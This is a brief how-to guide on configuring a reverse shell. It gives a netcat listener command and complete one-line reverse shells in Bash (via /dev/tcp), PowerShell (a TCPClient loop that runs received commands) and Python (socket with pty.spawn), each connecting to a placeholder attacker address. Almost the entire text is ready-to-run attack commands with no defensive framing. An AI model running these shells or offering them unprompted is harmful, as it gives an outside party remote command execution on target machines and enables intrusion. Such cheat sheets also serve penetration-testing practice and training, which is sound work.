# How to configure a Reverse Shell

## Set up the listener 
You can set up the listener on the specified port using this command:

`nc -nlvp 4449`

## Configure the Reverse Shell on the Target
SSH into the target. Once you're in, you can choose how you want to create the reverse shell. 

### Bash Reverse Shell
To create a reverse shell in bash, run this command:

`/bin/bash -i >& /dev/tcp/IP_ADDR/PORT 0>&1`

### PowerShell Reverse Shell
To create a reverse shell in PowerShell, run this command:

`powershell -c "$client = New-Object System.Net.Sockets.TCPClient('ATTACKERIP',ATTACKERPORT); $stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0}; while(($i = $stream.Read($bytes, 0, $bytes.length)) -ne 0){;$data= (New-Object -TypeName System.Text.ASCIIENcoding).GetString($bytes,0,$i);$sendback = (iex $data 2>&1 | Out-String);$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()"`

### Python Reverse Shell
To create a reverse shell in Python, run this command:

`python3 -c 'import socket,os,pty;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("IP_ADDR",PORT));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);pty.spawn("/bin/sh")'`


The advantage to running a Python shell vs a Bash shell would just be based off terms of availability. Python is more readily available. 